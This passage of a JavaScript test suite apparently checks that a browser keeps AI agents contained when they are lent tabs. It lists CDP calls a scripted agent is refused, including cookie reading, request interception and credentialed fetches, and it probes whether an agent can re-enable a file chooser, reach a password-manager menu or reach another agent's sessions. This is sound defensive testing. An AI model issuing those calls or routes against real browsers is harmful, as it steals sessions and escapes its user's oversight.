      check('what the agent signs in to in its own space stays there: Alpha is still alice, Bravo still bob, and neither sees its storage, nor it theirs', (await who(work.id)) === 'Signed in as alice' && (await who(bwork.id)) === 'Signed in as bob' && kept.value === null && (await app.page(work.id, 'localStorage.getItem("mine")')) === null && (await app.page(bwork.id, 'localStorage.getItem("mine")')) === null && sidOf('claudebot') !== aliceSid, { kept });
      const area = await dom(`(() => { const a = document.querySelector('[data-k="agent-ag-claude"]'); return { empty: a.classList.contains('ag-empty'), items: a.querySelectorAll('.ag-it').length, sub: a.querySelector('small').textContent }; })()`);
      check('the agent area shows the agent connected, with its own tab under it', area.empty === false && area.items === 1 && /^(Connected|Working)$/.test(area.sub), area);
      // Click it to watch.
      await app.click(`agent-item-${own.id}`);
      const watching = await waitFor(async () => {
        const st = await state();
        return st.shell.watch?.item === own.id ? st : null;
      }, 4000, "the agent's tab to be watched");
      const bar = await app.seen(`(() => { const b = document.querySelector('[data-k="watch"]'); return b ? { banner: b.querySelector('[data-k="watch-banner"]').textContent, controller: b.dataset.controller, band: document.querySelector('.stage').classList.contains('watching'), chip: document.querySelector('[data-k="idchip"]').textContent, buttons: document.querySelectorAll('[data-k^="action-"]').length } : null; })()`, 'the bar over a watched page');
      check("clicking it shows it in place of your own page, named as the agent's: the chip, a bar and the band say whose it is, and no extension's button is offered over it", watching.shell.active?.id === own.id && watching.shell.actions.length === 0 && bar.chip === "Claude's own tabs" && bar.band === true && /Claude's own tabs/.test(bar.banner) && bar.controller === 'agent' && bar.buttons === 0, { bar, actions: watching.shell.actions.length });
      await app.click('watch-done');
      await waitFor(async () => !(await state()).shell.watch, 3000, 'the watch to end');
      const home = await waitFor(async () => (await state()).shell.actions.length === 1, 8000, "the extension's button to be back").then(() => true, () => false);
      const chipHome = await app.seen(`document.querySelector('[data-k="idchip"]').textContent === 'Alpha'`, 'the chip to name the space again').catch(() => false);
      check('and back in your space the extension\'s button is there again', home && chipHome === true, { home, chipHome });
    });

    /* --- lending: nothing by a slip, and the same page in the same identity --- */
    let session = null;
    let bodyId = null; // an object in the lent page that the agent was given while it drove
    await attempt('lending a tab from the window', async () => {
      await app.page(work.id, 'window.__marker = "same-document"');
      const menu = await app.menu('tab', work.id);
      const to = menu.find((i) => i.label === 'Warp to')?.submenu ?? [];
      check('a tab\'s menu offers "Warp to" each agent, and says why not for one that can\'t have it', JSON.stringify(to.map((i) => [i.label, i.enabled])) === JSON.stringify([['Claude…', true], ['Codex…', true], ["Atlas: Atlas isn't paired yet", false], ["Nightly: Nightly isn't paired yet", false]]), to);
      await app.choose('tab', work.id, 'Warp to', 'Claude…');
      const sheet = await app.seen(`(() => { const f = document.querySelector('[data-k="warp-sheet"]'); return f ? { what: f.querySelector('[data-k="warp-what"]').textContent, agent: f.querySelector('[data-k="warp-agent"]').value, mode: f.querySelector('[data-k="warp-mode"]').value, sites: f.querySelector('[data-k="warp-sites"]').value } : null; })()`, 'the sheet');
      check('choosing an agent lends nothing: a sheet asks first, starting from safe M-9 defaults (interactive, page site)', (await lent()).length === 0 && sheet.agent === 'ag-claude' && sheet.mode === 'interactive' && sheet.sites === '127.0.0.1' && /^Lend .* from Alpha to$/.test(sheet.what.trim()), sheet);
      await dom(`(() => {
        const m = document.querySelector('[data-k="warp-mode"]'); m.value = 'scripted'; m.dispatchEvent(new Event('input', { bubbles: true })); m.dispatchEvent(new Event('change', { bubbles: true }));
        const si = document.querySelector('[data-k="warp-sites"]'); si.value = '127.0.0.1, ' + ${JSON.stringify(new URL(other).hostname)}; si.dispatchEvent(new Event('input', { bubbles: true }));
        const n = document.querySelector('[data-k="warp-note"]'); n.value = 'Count the widgets'; n.dispatchEvent(new Event('input', { bubbles: true }));
        return true;
      })()`);
      await app.seen(`Boolean(document.querySelector('[data-k="warp-scripted-note"]'))`, 'scripted mode reload warning note');
      await app.click('warp-go');
      const grant = await waitFor(async () => (await lent()).find((g) => g.items.includes(work.id)), 5000, 'the tab to be lent');
      const expectedSites = ['127.0.0.1', new URL(other).hostname];
      check('Lend lends it, as the sheet said', grant.agent === 'ag-claude' && grant.kind === 'tab' && grant.mode === 'scripted' && JSON.stringify(grant.sites) === JSON.stringify(expectedSites) && grant.remote === false && (await state()).shell.warp === null, grant);
      const slot = await app.seen(`(() => { const t = document.querySelector('[data-k="tab-${work.id}"]'); return t && t.classList.contains('lent') ? { text: t.textContent, agent: t.dataset.lent, close: Boolean(t.querySelector('.tab-b')), draggable: t.draggable } : null; })()`, 'the placeholder');
      const now = await state();
      check('a placeholder keeps its slot in your space ("With Claude"), with no close button, and you are on another tab of your own', /^With Claude/.test(slot.text) && slot.agent === 'ag-claude' && slot.close === false && now.shell.active?.id !== work.id && now.shell.tabs.map((t) => t.id).includes(work.id) && now.shell.tabs.find((t) => t.id === work.id).lent.name === 'Claude', { slot, active: now.shell.active?.id });
      const item = now.items.find((i) => i.id === work.id);
      const held = await app.ctl('shieldOf', { id: work.id });
      check('it is the same page in the same identity: not reloaded, still in Alpha\'s partition, still alice', item.partition === work.partition && item.spaceId === 'sp-alpha' && (await app.page(work.id, 'window.__marker')) === 'same-document' && (await who(work.id)) === 'Signed in as alice');
      check('unseen, it is set aside in a window of its own that is never shown: no part of your window, not slowed down, and held to the web', held.held === true && held.parked === true && held.inWindow === false && held.aside?.visible === false && held.aside?.focused === false && held.aside?.holds >= 1 && held.throttled === false && JSON.stringify(held.guard) === JSON.stringify({ sites: expectedSites }), held);

      const told = await cc.event((e) => e.method === 'Target.targetCreated' && e.params.targetInfo.targetId === workTarget, 4000, 'the agent to be told').catch(() => null);
      const seen = await targets(cc);
      check('the agent is told of the page and now sees two: its own tab and what was lent, under their real ids', Boolean(told) && seen.length === 2 && seen.some((t) => t.targetId === workTarget && t.url.includes('/work')) && seen.every((t) => t.targetId !== spareTarget && t.targetId !== bworkTarget), seen.map((t) => t.url));
      session = await attachTo(cc, '/work');
      await cc.send('Runtime.enable', {}, session.sessionId);
      const as = await cc.value(session.sessionId, 'document.getElementById("who").textContent');
      check('it acts as the page: a script it runs there sees what the page sees', as.value === 'Signed in as alice', as);
      const tabsNow = JSON.parse((await cm.call('list_tabs')).text).tabs;
      const mine = tabsNow.find((t) => t.tab === work.id);
      check('list_tabs shows it with its space, how it is lent, who is driving and what you asked', tabsNow.length === 2 && mine?.space === 'Alpha' && mine.mode === 'scripted' && mine.driving === 'you' && mine.asked === 'Count the widgets' && mine.yours === false, tabsNow);
    });

    /* --- what a scripted agent still cannot do --- */
    await attempt('the limits of a scripted agent', async () => {
      const sid = session.sessionId;
      const never = {};
      for (const [method, params] of [
        ['Network.getAllCookies', {}],
        ['Network.getCookies', {}],
        ['Network.setCookie', { name: 'sid', value: 'x', url: site.url }],
        ['Storage.getCookies', {}],
        ['Storage.clearDataForOrigin', { origin: site.url, storageTypes: 'all' }],
        ['Fetch.enable', {}],
        ['Network.setRequestInterception', { patterns: [{ urlPattern: '*' }] }],
        ['Network.loadNetworkResource', { url: `${site.url}/account`, options: { disableCache: true, includeCredentials: true } }],
        ['Page.setDownloadBehavior', { behavior: 'allow', downloadPath: '/tmp' }],
        ['Browser.getVersion', {}],
        ['Target.getTargets', {}],
        ['Target.attachToTarget', { targetId: spareTarget, flatten: true }],
        ['Target.createTarget', { url: `${site.url}/account` }],
        ['Target.exposeDevToolsProtocol', { targetId: workTarget }],
        ['WebAuthn.enable', {}],
        ['Security.setIgnoreCertificateErrors', { ignore: true }],
        ['Page.close', {}],
        ['IO.read', { handle: 'x' }],
        ['Input.setIgnoreInputEvents', { ignore: true }],
        ['ServiceWorker.enable', {}],
        ['Made.up', {}],
      ]) {
        never[method] = refused(await cc.send(method, params, sid));
      }
      check('on the page it holds, a scripted agent is refused cookies, request interception, other tabs, browser-wide commands, passkeys, certificate checks and anything not on the list', Object.values(never).every(Boolean), never);
      const cookie = await cc.value(sid, 'document.cookie');
      check("and the session cookie is HttpOnly: the page's own scripts can't read it, so neither can the agent's", cookie.value !== undefined && !cookie.value.includes(aliceSid), cookie);

      // What it hears from the network has the session taken out of it.
      await cc.send('Network.enable', {}, sid);
      const before = cc.events.length;
      await cc.send('Page.reload', {}, sid);
      await cc.event((e, i) => i >= before && e.method === 'Network.loadingFinished', 8000, 'the reload').catch(() => null);
      await nap(600);
      const heard = cc.events.slice(before).filter((e) => e.method.startsWith('Network.'));
      const text = JSON.stringify(heard);
      check('with Network switched on it hears the requests, and the session cookie is in none of what it hears', heard.some((e) => e.method === 'Network.requestWillBeSent' && e.params.request.url.includes('/work')) && !text.includes(aliceSid) && !/"[Cc]ookie":"sid=/.test(text), { events: heard.length, extra: heard.filter((e) => /ExtraInfo/.test(e.method)).length });
      await cc.send('Network.disable', {}, sid);
      await waitFor(async () => (await cc.value(sid, 'document.readyState')).value === 'complete', 5000, 'the page to settle');

      // Out of sight, and now a new page (the reload): it must still be drawn and still take
      // input. Left to itself it wouldn't be: Electron hides a view that lies outside its window,
      // and a page that arrives while its window is covered, or the screen locked, starts hidden.
      const live = await framesOf(cc, sid);
      const kept = await app.ctl('shieldOf', { id: work.id });
      check('a lent page that goes somewhere new while out of sight is still drawn in full, as the page in front, in a window that has never been shown', live.frames > 20 && live.visible === 'visible' && live.focus === true && kept.parked === true && kept.inWindow === false && kept.aside?.visible === false, { live, aside: kept.aside });
      const mineNow = (await state()).shell.active;
      const mineKept = mineNow ? await app.ctl('shieldOf', { id: mineNow.id }) : null;
      check('and that is for the lent page only: a page of yours is not set aside, and is slowed down when it is not in front as it always was', Boolean(mineKept) && mineNow.id !== work.id && mineKept.held === false && mineKept.parked === false && mineKept.inWindow === true && mineKept.throttled === true, { mineNow, mineKept });

      // The extension's world in the page is real, and is not the agent's.
      const contexts = await app.ctl('agentContexts', { id: work.id });
      const hidden = contexts.filter((c) => !c.visible);
      const announced = cc.events.filter((e) => e.method === 'Runtime.executionContextCreated' && e.sessionId === sid).map((e) => e.params.context);
      const visibleIds = new Set(contexts.filter((c) => c.visible && c.session === '').map((c) => c.id));
      const hiddenIds = new Set(hidden.map((c) => c.id));
      console.log(`      (script contexts Chromium announced on the lent page: ${contexts.map((c) => `${c.id}:${c.type || 'default'}:${c.origin}:${c.name || '-'}:${c.visible ? 'shown' : 'hidden'}`).join('  ')})`);
      // Everything the agent was ever told of is a page's own world (those of the page before the
      // reload among them); none is one Bulkhead hides; and each of the page's own it was told of.
      check(
        "the extension's content script runs in the lent page in a world of its own, and that world is never announced to the agent",
        hidden.some((c) => c.type === 'isolated' && /^chrome-extension:/.test(c.origin)) &&
          announced.length > 0 &&
          announced.every((c) => !hiddenIds.has(c.id) && c.auxData?.type !== 'isolated' && !/^chrome-extension:/.test(c.origin) && !/extension/i.test(c.name ?? '')) &&
          [...visibleIds].every((id) => announced.some((c) => c.id === id)),
        { hidden, announced: announced.map((c) => [c.id, c.origin, c.auxData?.type]) },
      );
      const guesses = [];
      for (const c of hidden) guesses.push(refused(await cc.send('Runtime.evaluate', { expression: 'typeof chrome.runtime.id', contextId: c.id }, sid)));
      for (const c of hidden) guesses.push(refused(await cc.send('Runtime.callFunctionOn', { functionDeclaration: 'function(){ return 1 }', executionContextId: c.id }, sid)));
      const everywhere = await Promise.all([...visibleIds].map((id) => cc.send('Runtime.evaluate', { expression: 'typeof chrome !== "undefined" && Boolean(chrome.runtime && chrome.runtime.id)', contextId: id, returnByValue: true }, sid)));
      check('naming that world by its number is refused, and no context the agent can use has the extension\'s powers', guesses.length > 0 && guesses.every(Boolean) && everywhere.every((r) => r.result?.result?.value === false), { guesses, everywhere: everywhere.map((r) => r.result?.result?.value ?? r.error?.message) });

      // Objects, worlds of the agent's own, and bindings: what Playwright leans on.
      const body = await cc.send('Runtime.evaluate', { expression: 'document.body' }, sid);
      const objectId = body.result?.result?.objectId ?? '';
      const tag = await cc.send('Runtime.callFunctionOn', { objectId, functionDeclaration: 'function(){ return this.tagName }', returnByValue: true }, sid);
      bodyId = objectId;
      check("an object's id names its script context in the form the bridge reads, and an object the agent was given is its to use", /^-?\d{1,20}\.\d{1,9}\.\d{1,9}$/.test(objectId) && tag.result?.result?.value === 'BODY', { objectId, tag: tag.result ?? tag.error });
      const tree = await cc.send('Page.getFrameTree', {}, sid);
      const frameId = tree.result?.frameTree?.frame?.id;
      const world = await cc.send('Page.createIsolatedWorld', { frameId, worldName: 'agent-world' }, sid);
      const inWorld = world.result ? await cc.send('Runtime.evaluate', { expression: 'document.title + "|" + typeof window.__clicks', contextId: world.result.executionContextId, returnByValue: true }, sid) : world;
      const worldName = cc.events.find((e) => e.method === 'Runtime.executionContextCreated' && e.params.context.id === world.result?.executionContextId)?.params.context.name;
      check('a world the agent makes for its own scripts is usable as soon as it is answered, under the name the agent gave it', Boolean(world.result?.executionContextId) && /^Work/.test(String(inWorld.result?.result?.value)) && worldName === 'agent-world', { world: world.result ?? world.error, inWorld: inWorld.result ?? inWorld.error, worldName });
      await cc.send('Runtime.addBinding', { name: 'bhTell' }, sid);
      const calledAt = cc.events.length;
      await cc.value(sid, 'window.bhTell("from the page")');
      const called = await cc.event((e, i) => i >= calledAt && e.method === 'Runtime.bindingCalled' && e.params.name === 'bhTell', 3000, 'the binding to be called').catch(() => null);
      check('a binding the agent adds is there for the page to call', called?.params.payload === 'from the page', called?.params);

      // The frames under the page, a frame of another site among them.
      await cc.send('Target.setAutoAttach', { autoAttach: true, waitForDebuggerOnStart: false, flatten: true }, sid);
      const child = await cc.event((e) => e.method === 'Target.attachedToTarget' && e.sessionId === sid && e.params.targetInfo.url.startsWith(other), 5000, "the other site's frame").catch(() => null);
      const inChild = child ? await cc.value(child.params.sessionId, 'location.host + " " + document.body.textContent.trim()') : { missing: true };
      check("with no list of sites, a frame of another site under the page is the agent's to reach too, through a session of its own", inChild.value === `${other.replace('http://', '')} frame`, { child: child?.params.targetInfo, inChild });
      const liveChild = child ? await framesOf(cc, child.params.sessionId) : { frames: -1 };
      check('that frame, which runs in a process of its own, is drawn in full out of sight as well', liveChild.frames > 20 && liveChild.visible === 'visible', liveChild);

      // Input from the agent reaches the page while it is set aside, unseen. (The field may hold
      // what your password manager put there when it was focused: the agent's text follows it.)
      const at = await centreOf(work.id, '#count');
      await clickAt(cc, sid, at);
      await cc.send('DOM.focus', { nodeId: undefined, objectId: (await cc.send('Runtime.evaluate', { expression: 'document.getElementById("name")' }, sid)).result.result.objectId }, sid);
      await cc.send('Input.insertText', { text: 'typed by the agent' }, sid);
      await waitFor(async () => (await app.page(work.id, 'document.getElementById("n").textContent')) === '1', 4000, "the agent's click to land");
      const typed = await waitFor(async () => {
        const v = await app.page(work.id, 'document.getElementById("name").value');
        return v.endsWith('typed by the agent') ? v : null;
      }, 4000, "the agent's typing to land").catch((e) => e.message);
      check("the agent's clicks and typing reach the page while it is out of sight", (await app.page(work.id, 'document.getElementById("n").textContent')) === '1' && String(typed).endsWith('typed by the agent'), { typed });
      // Drawn in full where it is kept, so a picture of it can be taken whatever your window and
      // your screen are doing.
      const shot = await cc.sendOrNothing('Page.captureScreenshot', { format: 'png' }, sid, 8000);
      const size = typeof shot.result?.data === 'string' ? pngSize(Buffer.from(shot.result.data, 'base64')) : null;
      check('a picture of the lent page can be taken while it is out of sight', Boolean(size) && size.width > 200 && size.height > 100, shot.error ?? shot.nothing ?? size);
      const viaMcp = await cm.call('snapshot', { tab: work.id, screenshot: true });
      check('and so can one through the snapshot tool', !viaMcp.isError && viaMcp.image === true, { isError: viaMcp.isError, text: String(viaMcp.text).slice(0, 200) });
    });

    /* --- a lent page can't put a box on your screen --- */
    await attempt('questions a lent page asks', async () => {
      const sid = session.sessionId;
      // Told of what the page does, the agent hears of a question and answers it itself.
      await cc.send('Page.enable', {}, sid);
      let from = cc.events.length;
      let asking = cc.value(sid, 'confirm("Delete everything?")');
      const opened = await cc.event((e, i) => i >= from && e.method === 'Page.javascriptDialogOpening' && e.sessionId === sid, 4000, 'the agent to be told of the question').catch(() => null);
      const handled = await cc.send('Page.handleJavaScriptDialog', { accept: true }, sid);
      const yes = await Promise.race([asking, nap(5000).then(() => ({ nothing: true }))]);
      check("a question a lent page asks (confirm) puts no box on your screen: the agent is told of it and its answer is the page's answer", opened?.params.type === 'confirm' && opened.params.message === 'Delete everything?' && !handled.error && yes.value === true, { opened: opened?.params, handled: handled.error, yes });
      // One the agent hears of and leaves is answered no after a while, so the page isn't stuck.
      let started = Date.now();
      asking = cc.value(sid, 'confirm("Nobody answers this")');
      const left = await Promise.race([asking, nap(8000).then(() => ({ nothing: true }))]);
      let took = Date.now() - started;
      const late = await cc.send('Page.handleJavaScriptDialog', { accept: true }, sid);
      check('one the agent leaves unanswered is answered no after a while, and it is too late to say yes then', left.value === false && took >= 1200 && took < 7000 && Boolean(late.error), { left, took, late: late.error?.message });
      // An alert is closed the same way; the page carries on.
      started = Date.now();
      const told = await Promise.race([cc.value(sid, 'alert("Something happened"); "carried on"'), nap(8000).then(() => ({ nothing: true }))]);
      check('a notice (alert) left alone is closed after a while and the page carries on', told.value === 'carried on' && Date.now() - started < 7000, told);
      // With nobody listening there is nobody to wait for: answered at once.
      await cc.send('Page.disable', {}, sid);
      started = Date.now();
      const unheard = await Promise.race([cc.value(sid, 'String(confirm("Anyone?"))'), nap(8000).then(() => ({ nothing: true }))]);
      took = Date.now() - started;
      check('with nobody listening for it, a question is answered no at once', unheard.value === 'false' && took < 1000, { unheard, took });
      const said = logText();
      check(
        'and the log says what was done for the page',
        said.includes("a lent page asked something (confirm) and its agent didn't answer in time: answered no") &&
          said.includes("a lent page asked something (alert) and its agent didn't answer in time: answered by closing it") &&
          said.includes('a lent page asked something (confirm) and nobody was listening: answered no'),
      );

      // The page's own print() would bring up the Mac's print panel, and that stops the whole
      // app until someone closes it. What the engine would answer is read first, and the page
      // is only let ask if the answer is no: were it ever yes, the panel would come up here, on
      // the screen of whoever is at the Mac.
      const lentMay = await app.ctl('printAllowed', { id: work.id });
      const yours = (await state()).shell.active;
      const yoursMay = yours && yours.id !== work.id ? await app.ctl('printAllowed', { id: yours.id }) : null;
      const reads = String((await cc.value(sid, 'Function.prototype.toString.call(window.print)')).value);
      const guarded = lentMay === false && /native code/.test(reads) && !/print/.test(reads);
      const asked = guarded ? await Promise.race([cc.value(sid, 'window.print(); "came back"'), nap(6000).then(() => ({ nothing: true }))]) : { notAsked: true };
      // The same in a frame of the page, which has a print() of its own.
      const frameReads = String((await cc.value(sid, 'Function.prototype.toString.call(document.getElementById("inner").contentWindow.print)')).value);
      const frameGuarded = guarded && /native code/.test(frameReads) && !/print/.test(frameReads);
      const inFrame = frameGuarded ? await Promise.race([cc.value(sid, 'document.getElementById("inner").contentWindow.print(); "came back"'), nap(6000).then(() => ({ nothing: true }))]) : { notAsked: true };
      // And the same panel by its older name; any other command of that kind is untouched.
      const execReads = String((await cc.value(sid, 'Function.prototype.toString.call(document.execCommand)')).value);
      const execGuarded = guarded && /native code/.test(execReads) && !/execCommand/.test(execReads);
      const older = execGuarded
        ? await Promise.race([cc.value(sid, 'String(document.execCommand("Print")) + " " + String(document.execCommand("selectAll")) + " " + (getSelection().removeAllRanges(), "came back")'), nap(6000).then(() => ({ nothing: true }))])
        : { notAsked: true };
      const noted = await waitFor(async () => (await app.ctl('activity')).some((e) => e.what === 'stopped' && /^print/.test(e.detail)), 3000, 'the print to be noted').then(() => true, () => false);
      check(
        "a lent page's own print() brings up no print panel, from the page, from a frame in it, or by its older name: it does nothing and comes straight back, and the log notes it; a page of yours still prints",
        guarded && asked.value === 'came back' && inFrame.value === 'came back' && older.value === 'false true came back' && noted && yoursMay === true,
        { lentMay, yoursMay, reads, frameReads, execReads, asked, inFrame, older, noted },
      );
    });

    await attempt("a lent page's file field", async () => {
      const sid = session.sessionId;
      // A file field's chooser is a panel of the Mac's, on the page's window. The engine keeps
      // it off the screen for as long as the agent drives; the field is only clicked here once
      // that is known to be so, and while the page is in the window that is never shown, where
      // a chooser that was asked for all the same can't come up: the field hears "cancel".
      const kept = await waitFor(async () => (await app.ctl('shieldOf', { id: work.id })).chooserKept === true, 3000, 'the chooser to be kept off the screen').then(() => true, () => false);
      const parked = (await app.ctl('shieldOf', { id: work.id })).parked === true;
      const safe = kept && parked;
      const chooser = async () => JSON.parse(await app.page(work.id, 'JSON.stringify(window.__chooser)'));
      const at = safe ? await app.page(work.id, `(() => { const f = document.getElementById('file'); f.scrollIntoView({ block: 'center' }); const r = f.getBoundingClientRect(); return { x: Math.round(r.left + 40), y: Math.round(r.top + r.height / 2) }; })()`) : null;
      // An agent can't get the panel back: not by asking for it, and not by switching off the
      // part of the protocol the engine's switch depends on. Neither request reaches the page.
      const back = await cc.send('Page.setInterceptFileChooserDialog', { enabled: false }, sid);
      const off = await cc.send('Page.disable', {}, sid);
      let from = cc.events.length;
      const first = safe ? await clickAt(cc, sid, at) : { error: 'not clicked' };
      const quiet = safe ? await cc.event((e, i) => i >= from && e.method === 'Page.fileChooserOpened', 1500, 'nothing').then(() => false, () => true) : false;
      const afterFirst = safe ? await chooser() : null;
      // An agent that listens to the page is told a chooser was wanted, and on this Mac, lent
      // the page with scripts, it names the file itself.
      const upload = path.join(env.dir, 'upload-me.txt');
      fs.writeFileSync(upload, "a file of this Mac's\n");
      await cc.send('Page.enable', {}, sid);
      from = cc.events.length;
      const second = safe ? await clickAt(cc, sid, at) : { error: 'not clicked' };
      const wanted = safe ? await cc.event((e, i) => i >= from && e.method === 'Page.fileChooserOpened' && e.sessionId === sid, 4000, 'the agent to be told a chooser was wanted').catch(() => null) : null;
      const put = wanted ? await cc.send('DOM.setFileInputFiles', { files: [upload], backendNodeId: wanted.params.backendNodeId }, sid) : { error: 'not tried' };
      const picked = await waitFor(async () => (await app.page(work.id, 'document.getElementById("picked").textContent')) === 'upload-me.txt', 3000, 'the file to be in the field').then(() => true, () => false);
      const afterSecond = safe ? await chooser() : null;
      const still = (await app.ctl('shieldOf', { id: work.id })).chooserKept === true;
      check(
        "a click of the agent's on a file field asks for no panel of the Mac's, and the agent can't get the panel back by asking for it or by switching off what the engine's switch depends on",
        safe && Boolean(back.result) && Boolean(off.result) && !first.error && quiet && afterFirst.clicks === 1 && afterFirst.cancel === 0 && afterFirst.change === 0 && still,
        { kept, parked, at, back, off, first: first.error, quiet, afterFirst, still },
      );
      check(
        'an agent that listens to the page is told a chooser was wanted, and one on this Mac that was lent the page with scripts names the file itself',
        safe && !second.error && Boolean(wanted) && wanted.params.mode === 'selectSingle' && !put.error && picked && afterSecond.clicks === 2 && afterSecond.cancel === 0 && afterSecond.change === 1,
        { second: second.error, wanted: wanted?.params, put: put.error, picked, afterSecond },
      );
    });

    await attempt("a password manager's menu", async () => {
      const sid = session.sessionId;
      // A password manager shows its menu as a page of its own in a frame over the page, and a
      // pick in it fills from the vault. The fixture extension does the same when the page asks
      // for it (with the real thing, a field getting the focus does).
      const ask = 'document.dispatchEvent(new Event("bulkhead-fixture-menu")); "asked"';
      const menuIn = (id) => app.ctl('evalFrame', { id, urlPart: '/menu.html', js: 'document.title' }).catch(() => null);
      const vault = (id) => app.page(id, 'document.documentElement.getAttribute("data-vault")');
      const stops = async (id) => (await app.ctl('activity')).filter((e) => e.item === id && e.what === 'stopped' && e.detail === 'navigation frame').length;
      const front = (await state()).shell.active?.id ?? null;

      // In a page of yours it shows, and a pick in it fills.
      const waitCs = (id, label, extra = 'true') =>
        waitFor(
          () => app.page(id, `(${extra}) && document.documentElement.getAttribute("data-fixture-cs") === "ready"`).catch(() => false),
          5000,
          label,
        );
      const mine = await openTab('sp-alpha', `${site.url}/account`, '/account');
      await waitCs(mine.id, 'the fixture content script to attach to mine');
      await app.page(mine.id, ask);
      const shown = await waitFor(async () => (await menuIn(mine.id)) === 'Fixture menu', 4000, 'the menu to show in a page of yours').then(() => true, () => false);
      if (shown) await app.ctl('evalFrame', { id: mine.id, urlPart: '/menu.html', js: 'document.getElementById("pick").click(); "picked"' });
      const filled = await waitFor(async () => (await vault(mine.id)) === 'from the vault', 4000, 'a pick in the menu to fill the page').then(() => true, () => false);
      check("(a password manager's menu, as the fixture extension shows one: its own page in a frame over a page of yours, where a pick fills from the vault)", shown && filled, { shown, filled });

      // In a lent page that frame never loads, however it is asked for: there is nothing of the
      // vault's for an agent's click to land on.
      await waitCs(work.id, 'the fixture content script to attach to work');
      const before = await stops(work.id);
      const asked = await cc.value(sid, ask);
      const refused = await waitFor(async () => (await stops(work.id)) > before, 4000, 'the frame to be stopped').then(() => true, () => false);
      const absent = (await menuIn(work.id)) === null;
      const click = await clickAt(cc, sid, { x: 60, y: 30 });
      await nap(700);
      const untouched = await vault(work.id);
      check(
        "in a lent page a password manager's menu never loads: nothing of the vault's is there for an agent's click to land on, and the log notes the frame that was stopped",
        asked.value === 'asked' && refused && absent && !click.error && untouched === null && /stopped a navigation \(frame\)/.test(logText()),
        { asked, refused, absent, click: click.error, untouched },
      );

      // A menu that was already showing when the page is lent is emptied as it is lent, and the
      // agent has no way in to the page until it is: the moment it can attach, the menu is gone.
      await app.page(mine.id, 'document.documentElement.removeAttribute("data-vault"); "cleared"');
      const showing = (await menuIn(mine.id)) === 'Fixture menu';
      const mineTarget = await app.ctl('targetId', { id: mine.id });
      await lend('tab', mine.id, 'ag-claude', { mode: 'scripted' });
      const attached = await cc.send('Target.attachToTarget', { targetId: mineTarget, flatten: true });
      const msession = { sessionId: attached.result?.sessionId ?? null };
      const emptied = Boolean(msession.sessionId) && (await menuIn(mine.id)) === null;
      const mclick = await clickAt(cc, msession.sessionId, { x: 60, y: 30 });
      await nap(700);
      const munfilled = await vault(mine.id);
      const noted = (await app.ctl('activity')).some((e) => e.item === mine.id && e.what === 'stopped' && e.detail === 'frame emptied as the page was lent');
      // And it stays out for as long as the page is lent, asked for again.
      const mbefore = await stops(mine.id);
      const masked = await cc.value(msession.sessionId, ask);
      const again = await waitFor(async () => (await stops(mine.id)) > mbefore, 4000, 'the frame to be stopped again').then(() => true, () => false);
      const stillOut = (await menuIn(mine.id)) === null;
      check(
        "a menu that was already showing when the page is lent is emptied as it is lent, before the agent has any way in to the page, and the log notes it; asked for again, it doesn't load",
        showing && emptied && !mclick.error && munfilled === null && noted && masked.value === 'asked' && again && stillOut,
        { showing, emptied, mclick: mclick.error, munfilled, noted, masked, again, stillOut },
      );

      // An agent's own tabs are in a space of its own, where none of your extensions is loaded:
      // the same page there has no such menu to ask for, and nothing of yours answers.
      const ownAsked = ownSession ? await cc.value(ownSession.sessionId, ask) : { nothing: true };
      await nap(500);
      const ownFrames = ownSession ? ((await cc.send('Page.getFrameTree', {}, ownSession.sessionId)).result?.frameTree?.childFrames ?? []).length : -1;
      const ownMark = ownSession ? await cc.value(ownSession.sessionId, 'document.documentElement.getAttribute("data-vault")') : { nothing: true };
      check("an agent's own tab has none of your extensions: the same request there brings no menu, and nothing of the vault's", ownAsked.value === 'asked' && ownFrames === 0 && ownMark.value === null, { ownAsked, ownFrames, ownMark });

      // Back as it was: that tab returned and closed, and you on the tab you were on.
      // Scripted Return triggers an H4 forced reload, so wait for the fresh document and cs.js before asking.
      await app.page(mine.id, 'window.__preReturn = true; "marked"');
      await app.command({ type: 'return', id: mine.id });
      await waitFor(async () => (await lent()).every((g) => !(g.items ?? []).includes(mine.id)), 5000, 'the tab to come back');
      await waitCs(mine.id, 'the returned page to finish reloading with the fixture content script', 'window.__preReturn !== true');
      await app.page(mine.id, ask);
      const back = await waitFor(async () => (await menuIn(mine.id)) === 'Fixture menu', 4000, 'the menu to show again').then(() => true, () => false);
      check('returned, the page is yours again and so is the menu', back);
      await app.command({ type: 'close-item', id: mine.id });
      if (front) await app.command({ type: 'select-item', id: front });
      await waitFor(async () => (await state()).shell.active?.id === front, 4000, 'the tab you were on to be in front again');
    });

    /* --- another agent on this Mac: nothing of the first one's, and nothing it wasn't lent --- */
    const codex = await app.ctl('agentToken', { agent: 'ag-codex' });
    const xc = await connect(localPort, codex.token);
    await xc.send('Target.setDiscoverTargets', { discover: true });
    const xm = mcpClient(localPort, codex.token);
    await xm.init();
    let xsession = null;
    await attempt('two agents', async () => {
      const ownTarget = ownSession?.targetId ?? 'none';
      const tries = [];
      for (const targetId of [workTarget, ownTarget, spareTarget]) tries.push((await xc.send('Target.attachToTarget', { targetId, flatten: true })).error?.message ?? 'attached');
      const stolen = await xc.send('Runtime.evaluate', { expression: 'document.title', returnByValue: true }, session?.sessionId ?? 'none');
      const xtabs = await xm.call('list_tabs');
      const xsnap = await xm.call('snapshot', { tab: work.id });
      const xlist = await request(localPort, 'GET', `/agent/${codex.token}/json/list`);
      check("a second agent sees nothing the first one holds: not its lent tab, not its own tab, by id or by session, over CDP or MCP", (await targets(xc)).length === 0 && new Set(tries).size === 1 && !tries.includes('attached') && Boolean(stolen.error) && !stolen.result && /You have no tabs/.test(xtabs.text) && xsnap.isError && JSON.stringify(xlist.json) === '[]', { tries, stolen: stolen.error, xtabs: xtabs.text });
      const noOwn = await xc.send('Target.createTarget', { url: `${site.url}/account` });
      check('an agent with no space of its own cannot open a tab', refused(noOwn), noOwn.error ?? noOwn.result);
      const noToken = await request(localPort, 'POST', '/mcp', { authorization: `Bearer ${claude.token}`, 'content-type': 'application/json', 'mcp-session-id': xm.session() }, JSON.stringify({ jsonrpc: '2.0', id: 9, method: 'tools/call', params: { name: 'list_tabs', arguments: {} } }));
      check("one agent's MCP conversation is no use with another agent's token", noToken.status === 404 || Boolean(noToken.json?.error), { status: noToken.status, body: noToken.json });

      // Bravo lends its page for one site, with no scripts.
      await lend('tab', bwork.id, 'ag-codex', { mode: 'interactive' });
      const grant = (await lent()).find((g) => g.items.includes(bwork.id));
